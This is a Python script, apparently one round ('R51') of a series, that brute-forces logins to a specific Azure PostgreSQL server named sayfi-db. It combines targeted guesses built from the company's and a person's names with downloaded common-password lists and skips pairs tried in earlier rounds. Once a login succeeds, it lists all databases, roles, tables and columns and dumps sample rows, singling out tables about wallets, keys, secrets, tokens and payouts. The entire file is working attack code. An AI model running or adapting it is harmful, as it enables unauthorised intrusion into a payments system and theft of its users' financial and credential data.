#!/usr/bin/env python3
# R51 sayfi-db (Azure PostgreSQL) bounded online auth sweep.
# Read-only on success. No tokens/secrets embedded. Deterministic schedule.
import os, sys, time, json, re, urllib.request

HOST = os.environ.get("PGHOST", "sayfi-db.postgres.database.azure.com")
PORT = int(os.environ.get("PGPORT", "5432"))
START = int(os.environ.get("START", "0"))
COUNT = int(os.environ.get("COUNT", "40"))
BUDGET_SEC = int(os.environ.get("BUDGET_SEC", "3150"))
SLEEP = float(os.environ.get("SLEEP", "0.0"))
CONC = int(os.environ.get("CONC", "16"))
RUN_TAG = os.environ.get("RUN_TAG", "r51")

USERS = ["sayfi","sayfiadmin","sayfi_admin","postgres","sayfidb","sayfi-db","sayfi_ops","sayfiops",
         "seun","admin","pgadmin","ops","sayfi_db","seunontech","madebyseun","seunont","sayfi_prod",
         "sayfidbadmin","sayfiweb","sayfi_web","sayfiapp","root","web","daemon","helios",
         "ibrahimseun","seunibrahim","ibrahim","usesayfi","sayfiuser","sayfi_user","sayfilabs","sayfi_labs","sayfi_pg","dbadmin"]

BASES = ["sayfi","Sayfi","SAYFI","seun","Seun","SEUN","sayfiadmin","sayfi_admin","sayfiops","sayfi_ops",
         "sayfidb","sayfi_db","sayfi-db","seunontech","SeunOnTech","madebyseun","MadeBySeun","sayfiweb",
         "sayfi_web","sayfiapp","usesayfi","sayfi.xyz","lagos","Lagos","solana","Solana","helios","Helios",
         "gateway","Gateway","money","Money","wallet","Wallet","pay","Pay","payments","Payments",
         "presentation","Presentation","treasury","Treasury","ops","Ops","admin","Admin","database",
         "Database","postgres","Postgres","root","Root","Sayfi@2026","Sayfi@2027","sayfi@2026","sayfi@2027",
         "sayfi2024","sayfi2025","sayfi2026","sayfi2027","Sayfi2024","Sayfi2025","Sayfi2026","Sayfi2027",
         "Seun@2026","Seun@2027","Seun2026","Seun2027","Seun2026!","Seun@123","seun@2026","seun2026"]

SUFFIXES = ["2026","2027","2026!","2027!","@2026","@2027","2026@","2027@","2026#","2027#","2026$","2027$",
            "#2026","#2027","$2026","$2027","@2026!","@2027!","2026@!","2027@!","2026!@#","2027!@#",
            ".2026",".2027","_2026","_2027","-2026","-2027","2026.","2027.","2026_","2027_","2026-","2027-",
            "2025","2025!","@2025","2025@","2024","2024!","@2024","2024@","123","1234","12345","123456",
            "1","12","01","007","!","@","#","$",".","_","-","!@#","@123","#123","!2026","!2027","!2025",
            "@1234","123!","123@","1234!","12345!","123456!","456","789","1990","1991","1992","1993",
            "1995","1998","2000","2020","2021","2022","2023","@2023","@2022","@2021","@2020",
            "2026$$","2026@@","2027$$","2027@@","@2026#","@2027#"]

R6_TRIED = {("sayfi","sayfi"),("sayfi","sayfi-db"),("sayfi","sayfi123"),("sayfi","Sayfi2026!"),
            ("sayfi","sayfi2026"),("sayfi","sayfi@2026"),("sayfiadmin","sayfi"),("sayfiadmin","Sayfi2026!"),
            ("sayfi_admin","sayfi"),("sayfi_admin","Sayfi2026!"),("sayfi_ops","sayfi"),("sayfi_ops","sayfi_ops"),
            ("sayfi_ops","Sayfi2026!"),("ops","sayfi"),("ops","ops"),("postgres","sayfi"),
            ("postgres","postgres"),("sayfidb","sayfidb"),("sayfi-db","sayfi-db"),("sayfi","sayfi-db-2026")}

ALREADY_TRIED = [["admin", "Sayfi2026!"], ["admin", "Sayfi@2026"], ["admin", "sayfi.xyz"], ["admin", "sayfi2026"], ["administrator", "Sayfi2026!"], ["administrator", "sayfi2026"], ["daemon", "Sayfi2026!"], ["helios", "Sayfi2026!"], ["madebyseun", "Sayfi2026!"], ["ops", "Sayfi2026!"], ["ops", "Sayfi@2026"], ["ops", "ops"], ["ops", "sayfi"], ["pgadmin", "Sayfi2026!"], ["pgadmin", "Sayfi@2026"], ["postgres", "Sayfi2026"], ["postgres", "Sayfi2026!"], ["postgres", "Sayfi@2026"], ["postgres", "SayfiLabs2026"], ["postgres", "celebrate2026"], ["postgres", "postgres"], ["postgres", "sayfi"], ["postgres", "sayfi.xyz"], ["postgres", "sayfi2026"], ["postgres", "sayfi@2026"], ["postgres", "sayfi_2026"], ["postgres", "usesayfi2026"], ["root", "Sayfi2026!"], ["sayfi", "Sayfi2026"], ["sayfi", "Sayfi2026!"], ["sayfi", "Sayfi@2026"], ["sayfi", "Sayfi@2027"], ["sayfi", "SayfiLabs2026"], ["sayfi", "celebrate2026"], ["sayfi", "sayfi"], ["sayfi", "sayfi-db"], ["sayfi", "sayfi-db-2026"], ["sayfi", "sayfi.xyz"], ["sayfi", "sayfi123"], ["sayfi", "sayfi2026"], ["sayfi", "sayfi2026!"], ["sayfi", "sayfi@2026"], ["sayfi", "sayfi_2026"], ["sayfi", "usesayfi2026"], ["sayfi-db", "Sayfi2026!"], ["sayfi-db", "Sayfi@2026"], ["sayfi-db", "sayfi-db"], ["sayfi_admin", "Sayfi2026"], ["sayfi_admin", "Sayfi2026!"], ["sayfi_admin", "Sayfi@2026"], ["sayfi_admin", "sayfi"], ["sayfi_db", "Sayfi2026!"], ["sayfi_ops", "Sayfi2026!"], ["sayfi_ops", "Sayfi@2026"], ["sayfi_ops", "sayfi"], ["sayfi_ops", "sayfi_ops"], ["sayfi_prod", "Sayfi2026!"], ["sayfi_web", "Sayfi2026!"], ["sayfiadmin", "Sayfi2026"], ["sayfiadmin", "Sayfi2026!"], ["sayfiadmin", "Sayfi@2026"], ["sayfiadmin", "Sayfi@2027"], ["sayfiadmin", "SayfiLabs2026"], ["sayfiadmin", "sayfi"], ["sayfiadmin", "sayfi.xyz"], ["sayfiadmin", "sayfi2026"], ["sayfiadmin", "sayfi@2026"], ["sayfiadmin", "usesayfi2026"], ["sayfiapp", "Sayfi2026!"], ["sayfidb", "Sayfi2026"], ["sayfidb", "Sayfi2026!"], ["sayfidb", "Sayfi@2026"], ["sayfidb", "SayfiLabs2026"], ["sayfidb", "sayfi2026"], ["sayfidb", "sayfi@2026"], ["sayfidb", "sayfidb"], ["sayfidbadmin", "Sayfi2026!"], ["sayfiops", "Sayfi2026!"], ["sayfiops", "Sayfi@2026"], ["sayfiweb", "Sayfi2026!"], ["seun", "Sayfi2026!"], ["seun", "Sayfi@2026"], ["seunont", "Sayfi2026!"], ["seunontech", "Sayfi2026!"], ["web", "Sayfi2026!"]]
ALREADY_TRIED = set(tuple(x) for x in ALREADY_TRIED)

def classes(p):
    c = 0
    if re.search(r'[a-z]', p): c += 1
    if re.search(r'[A-Z]', p): c += 1
    if re.search(r'[0-9]', p): c += 1
    if re.search(r'[^a-zA-Z0-9]', p): c += 1
    return c

def gen_templates(mincls):
    out, seen = [], set()
    for b in BASES:
        forms = [b, b.capitalize(), b.upper()]
        if b.isupper(): forms = [b, b.capitalize(), b.lower()]
        for s in SUFFIXES:
            for f in forms:
                p = f + s
                if p in seen: continue
                if 8 <= len(p) <= 63 and classes(p) >= mincls:
                    seen.add(p); out.append(p)
    return out

COMMON_URLS = [
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/Pwdb_top-10000.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10k-most-common.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/probable-v2_top-12000.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/xato-net-10-million-passwords-10000.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/darkweb2017_top-10000.txt",
]

CURATED = [
    "Sayfi2026!", "Sayfi@2026", "Sayfi2026", "Sayfi@2027", "Sayfi2027!", "Sayfi@2026!", "Sayfi#2026",
    "Sayfi$2026", "Sayfi.2026", "Sayfi_2026", "Sayfi-2026", "sayfi@2026!", "sayfi2026!", "sayfi@2026",
    "Sayfi2025!", "Sayfi@2025", "Sayfi2025", "Sayfi@2024", "Sayfi2024!", "Sayfi@2026#",
    "Seun@2026", "Seun2026!", "Seun@2027", "Seun2027!", "Seun2026", "Seun@2025", "seun@2026", "Seun@123",
    "Seun@1234", "Seun@1990", "Seun@1995", "SeunOnTech@2026", "SeunOnTech2026!", "madebyseun@2026",
    "MadeBySeun@2026", "MadeBySeun2026!", "sayfiadmin@2026", "SayfiAdmin@2026", "sayfiadmin2026!",
    "sayfi_admin@2026", "sayfi_ops@2026", "SayfiOps@2026", "sayfiops@2026", "Password@123", "Password123!",
    "Password@2026", "Password2026!", "Admin@123", "Admin123!", "Admin@2026", "Admin2026!", "P@ssw0rd",
    "P@ssw0rd!", "Passw0rd!", "Welcome@123", "Welcome@2026", "Qwerty@123", "Root@123", "Test@123",
]

LEET_MAP = {"a": "@", "e": "3", "i": "1", "o": "0", "s": "$"}

def leet(w, mode=0):
    out = []
    for i, ch in enumerate(w):
        l = ch.lower()
        if l in LEET_MAP and ((mode == 0 and i in (0, 2, 4)) or (mode == 1 and i in (1, 3)) or (mode == 2 and l in "aso")):
            out.append(LEET_MAP[l])
        else:
            out.append(ch)
    return "".join(out)

def fetch_common_words(limit=4000):
    words, seen = [], set()
    for url in COMMON_URLS:
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "curl/8.5"})
            data = urllib.request.urlopen(req, timeout=30).read().decode("utf-8", "replace")
        except Exception as e:
            print("R51_COMMON_FETCH_ERR url=%s err=%s" % (url, str(e)[:120]), flush=True)
            continue
        n = 0
        for line in data.splitlines():
            p = line.strip()
            if not p or len(p) > 40: continue
            if re.fullmatch(r'[A-Za-z][A-Za-z0-9]{4,19}', p):
                pl = p.lower()
                if pl not in seen:
                    seen.add(pl); words.append(pl); n += 1
                    if len(words) >= limit: break
        print("R51_COMMON_FETCH_OK url=%s words=%d new=%d" % (url, len(words), n), flush=True)
        if len(words) >= limit: break
    return words

def gen_common_pws(words):
    # 1) raw common entries passing complexity
    out, seen = [], set()
    for w in words:
        for p in (w, w.capitalize(), w.upper()):
            if 8 <= len(p) <= 63 and classes(p) >= 3 and p not in seen:
                seen.add(p); out.append(p)
    # 2) mutated common words with complexity
    msuf = ["1!", "123!", "@123", "@1234", "@2026", "2026!", "2026@", "@2025", "2025!", "@2024", "2024!",
            "123", "1234", "@12345", "!@#", "#2026", "2026#", "2027!", "@2027", "007!", "1@23"]
    words2 = [w for w in words[:1500] if 3 <= len(w) <= 16]
    for w in words2:
        for s in msuf:
            bases = [w.capitalize(), w.upper() if len(w) <= 8 else w.capitalize(), w]
            if s[0].isalpha() or s[0].isdigit():
                bases.append(leet(w))
                bases.append(leet(w).capitalize())
            for b in bases:
                p = b + s
                if 8 <= len(p) <= 63 and classes(p) >= 3 and p not in seen:
                    seen.add(p); out.append(p)
    return out

def build_passwords():
    t1 = gen_templates(3)
    common = gen_common_pws(fetch_common_words())
    t3 = gen_templates(2)
    tp = []
    seen = set()
    def add(p):
        if p not in seen:
            seen.add(p); tp.append(p)
    for p in CURATED: add(p)
    for p in t1[:350]: add(p)
    for p in common[:450]: add(p)
    for p in t1[350:]: add(p)
    for p in common[450:]: add(p)
    for p in t3: add(p)
    return tp[:2800]

def build_schedule(pw):
    rows = []
    for ui, u in enumerate(USERS):
        w = 1.12 ** ui
        for pi, p in enumerate(pw):
            if (u, p) in R6_TRIED or (u, p) in ALREADY_TRIED: continue
            rows.append((pi * w, ui, pi))
    rows.sort()
    return [(USERS[ui], pw[pi]) for _, ui, pi in rows]

def dump_str(v):
    if isinstance(v, (bytes, bytearray)):
        try: return v.decode('utf-8','replace')
        except Exception: return repr(v)
    if v is None: return None
    if isinstance(v, (str, int, float, bool)): return v
    return str(v)

def enumerate_db(conn, u, p, log):
    def w(s):
        print(s, flush=True); log.append(s)
    def q(c, sql, timeout=15000):
        cur = c.cursor()
        cur.execute("SET statement_timeout = %s", (timeout,))
        cur.execute(sql)
        cols = [d[0] for d in cur.description] if cur.description else []
        rows = cur.fetchall() if cur.description else []
        cur.close()
        return cols, rows
    w(" ")
    w("=== R51_FOUND_OK user=%s pass=%s ===" % (u, p))
    try:
        cols, rows = q(conn, "select current_user, current_database(), version(), inet_server_addr()::text, inet_client_addr()::text, current_setting('server_version')")
        for r in rows: w("R51_SERVER " + json.dumps([dump_str(x) for x in r]))
    except Exception as e:
        w("R51_SERVER_ERR " + str(e)[:200])
    for label, sql in [
        ("DBS", "select datname, pg_size_pretty(pg_database_size(datname)) from pg_database order by 1"),
        ("ROLES", "select rolname, rolsuper, rolcanlogin, rolcreatedb, rolbypassrls, rolreplication from pg_roles order by 1"),
        ("SCHEMAS", "select nspname, pg_get_userbyid(nspowner) from pg_namespace where nspname not like 'pg_%' and nspname <> 'information_schema' order by 1"),
        ("EXTENSIONS", "select extname, extversion from pg_extension order by 1"),
    ]:
        try:
            cols, rows = q(conn, sql)
            w("R51_%s cols=%s" % (label, cols))
            for r in rows: w("R51_%s %s" % (label, json.dumps([dump_str(x) for x in r])))
        except Exception as e:
            w("R51_%s_ERR %s" % (label, str(e)[:200]))
    try:
        _, rows = q(conn, "select datname from pg_database where datname not in ('template0','template1') order by 1")
        dbs = [r[0] for r in rows]
    except Exception as e:
        dbs = []; w("R51_DBLIST_ERR " + str(e)[:200])
    import psycopg2
    interest = re.compile(r'invit|session|operator|user|pay|link|config|setting|treasury|wallet|fee|key|secret|account|merchant|payout|withdraw|transact|trade|revenue|infra|admin|auth|passkey|cred|token|balance|order|deposit|swap|webhook|event|log|audit|job|cluster|node|rpc|chain|asset', re.I)
    total_bytes = 0
    MAX_BYTES = 2_500_000
    for db in dbs:
        c2 = None
        try:
            c2 = psycopg2.connect(host=HOST, port=PORT, dbname=db, user=u, password=p, sslmode='require', connect_timeout=10, application_name='r51probe')
            w("=== R51_DB_START db=%s ===" % db)
            try:
                _, rows = q(c2, "select table_schema||'.'||table_name from information_schema.tables where table_schema not in ('pg_catalog','information_schema') order by 1")
                tabs = [r[0] for r in rows]
                w("R51_TABLES db=%s n=%d list=%s" % (db, len(tabs), ",".join(tabs[:400])))
            except Exception as e:
                w("R51_TABLES_ERR " + str(e)[:200]); tabs = []
            try:
                _, rows = q(c2, "select table_schema||'.'||table_name||'|'||column_name||'|'||data_type from information_schema.columns where table_schema not in ('pg_catalog','information_schema') order by table_schema, table_name, ordinal_position")
                for r in rows: w("R51_COL db=%s %s" % (db, r[0]))
            except Exception as e:
                w("R51_COLS_ERR " + str(e)[:200])
            try:
                _, rows = q(c2, "select table_schema||'.'||table_name from information_schema.views where table_schema not in ('pg_catalog','information_schema') order by 1")
                for r in rows: w("R51_VIEW db=%s %s" % (db, r[0]))
            except Exception as e:
                w("R51_VIEWS_ERR " + str(e)[:200])
            try:
                _, rows = q(c2, "select n.nspname||'.'||p.proname||'('||pg_get_function_identity_arguments(p.oid)||')' from pg_proc p join pg_namespace n on n.oid=p.pronamespace where n.nspname not in ('pg_catalog','information_schema') order by 1 limit 200")
                for r in rows: w("R51_FUNC db=%s %s" % (db, r[0]))
            except Exception as e:
                w("R51_FUNCS_ERR " + str(e)[:200])
            for t in tabs:
                s, _, tn = t.partition('.')
                ident = '"%s"."%s"' % (s.replace('"','""'), tn.replace('"','""'))
                try:
                    _, rows = q(c2, "select count(*) from %s" % ident, timeout=8000)
                    w("R51_COUNT db=%s t=%s n=%s" % (db, t, rows[0][0]))
                except Exception as e:
                    w("R51_COUNT_ERR db=%s t=%s %s" % (db, t, str(e)[:120]))
                try:
                    cur = c2.cursor()
                    cur.execute("SET statement_timeout = 12000")
                    cur.execute("select row_to_json(t) from (select * from %s limit 5) t" % ident)
                    nrow = 0
                    for (js,) in cur.fetchall():
                        line = "R51_ROW db=%s t=%s %s" % (db, t, json.dumps(js, default=str))
                        total_bytes += len(line)
                        if total_bytes <= MAX_BYTES:
                            w(line)
                        nrow += 1
                    cur.close()
                    if nrow == 0: w("R51_ROW_EMPTY db=%s t=%s" % (db, t))
                except Exception as e:
                    w("R51_ROW_ERR db=%s t=%s %s" % (db, t, str(e)[:160]))
            w("=== R51_DB_END db=%s ===" % db)
        except Exception as e:
            w("R51_DB_CONN_ERR db=%s %s" % (db, str(e)[:200]))
        finally:
            if c2 is not None:
                try: c2.close()
                except Exception: pass
    w("=== R51_ENUM_DONE bytes=%d ===" % total_bytes)

def attempt_one(u, p, sleep_hint=0.0):
    import psycopg2
    t0 = time.time()
    for attempt in range(4):
        conn = None
        try:
            conn = psycopg2.connect(host=HOST, port=PORT, dbname='postgres', user=u, password=p,
                                    sslmode='require', connect_timeout=12, application_name='r51probe')
            conn.autocommit = True
            return ("OK", conn, time.time() - t0)
        except psycopg2.OperationalError as e:
            msg = str(e).strip().replace('\n', ' ')
            if 'password authentication failed' in msg:
                return ("AUTHFAIL", None, time.time() - t0)
            if attempt >= 3:
                return ("ERR " + msg[:160], None, time.time() - t0)
            time.sleep(1.0 + attempt * 3.0)
        except Exception as e:
            if attempt >= 3:
                return ("EXC " + str(e)[:160], None, time.time() - t0)
            time.sleep(1.0 + attempt * 3.0)
    return ("ERR exhausted", None, time.time() - t0)

def main():
    import hashlib, threading
    from concurrent.futures import ThreadPoolExecutor, wait, FIRST_COMPLETED
    t_start = time.time()
    pw = build_passwords()
    sched = build_schedule(pw)
    h = hashlib.sha256(("\n".join(u + "\x00" + p for u, p in sched)).encode()).hexdigest()[:16]
    hp = hashlib.sha256(("\n".join(pw)).encode()).hexdigest()[:16]
    print("R51_%s CONFIG host=%s port=%d users=%d pw_pool=%d pw_hash=%s combos=%d sched_hash=%s conc=%d start=%d count=%d budget=%ds" % (
        RUN_TAG, HOST, PORT, len(USERS), len(pw), hp, len(sched), h, CONC, START, COUNT, BUDGET_SEC), flush=True)
    print("R51_%s SCHED_HEAD %s" % (RUN_TAG, json.dumps(sched[START:START+6])), flush=True)
    end = START + COUNT
    if end > len(sched): end = len(sched)
    lock = threading.Lock()
    state = {"done": 0, "ok": False, "errors": 0, "found": None, "conn": None, "stopped": None}
    stop = threading.Event()

    def work(idx):
        if stop.is_set():
            return None
        u, p = sched[idx]
        res, conn, el = attempt_one(u, p)
        with lock:
            if res == "OK":
                if not state["ok"]:
                    state["ok"] = True; state["found"] = (idx, u, p); state["conn"] = conn
                    print("R51_%s #%d u=%s p=%s OK %.2fs" % (RUN_TAG, idx, u, p, el), flush=True)
                    log = []
                    try:
                        enumerate_db(conn, u, p, log)
                    except Exception as e:
                        print("R51_ENUM_EXC " + str(e)[:300], flush=True)
                    stop.set()
                else:
                    try: conn.close()
                    except Exception: pass
                return ("OK",)
            state["done"] += 1
            if res == "AUTHFAIL":
                print("R51_%s #%d u=%s p=%s AUTHFAIL %.2fs" % (RUN_TAG, idx, u, p, el), flush=True)
            else:
                state["errors"] += 1
                print("R51_%s #%d u=%s p=%s %s %.2fs" % (RUN_TAG, idx, u, p, res, el), flush=True)
            if state["done"] % 100 == 0:
                el2 = time.time() - t_start
                print("R51_%s PROGRESS attempted=%d errors=%d elapsed=%.1fs rate=%.2f/s last_idx=%d" % (
                    RUN_TAG, state["done"], state["errors"], el2, state["done"] / max(el2, 0.001), idx), flush=True)
        if SLEEP > 0:
            time.sleep(SLEEP)
        return ("DONE",)

    next_idx = START
    inflight = set()
    last_submit = time.time()
    with ThreadPoolExecutor(max_workers=CONC) as ex:
        while next_idx < end or inflight:
            while next_idx < end and len(inflight) < CONC and not stop.is_set():
                if time.time() - t_start > BUDGET_SEC:
                    state["stopped"] = "TIME_BUDGET"; stop.set(); break
                inflight.add(ex.submit(work, next_idx)); next_idx += 1
            if not inflight:
                break
            done_f, inflight = wait(inflight, timeout=1.0, return_when=FIRST_COMPLETED)
            if stop.is_set() and not inflight:
                break
        stop.set()
        if inflight:
            wait(inflight, timeout=60)
    if state["conn"] is not None:
        try: state["conn"].close()
        except Exception: pass
    attempted = state["done"] + (1 if state["ok"] else 0)
    print("R51_%s DONE ok=%s attempted=%d errors=%d range_start=%d next_start_if_nohit=%d stopped=%s elapsed=%.1fs rate=%.2f/s" % (
        RUN_TAG, state["ok"], attempted, state["errors"], START, START + attempted, state["stopped"],
        time.time() - t_start, attempted / max(time.time() - t_start, 0.001)), flush=True)

if __name__ == "__main__":
    main()
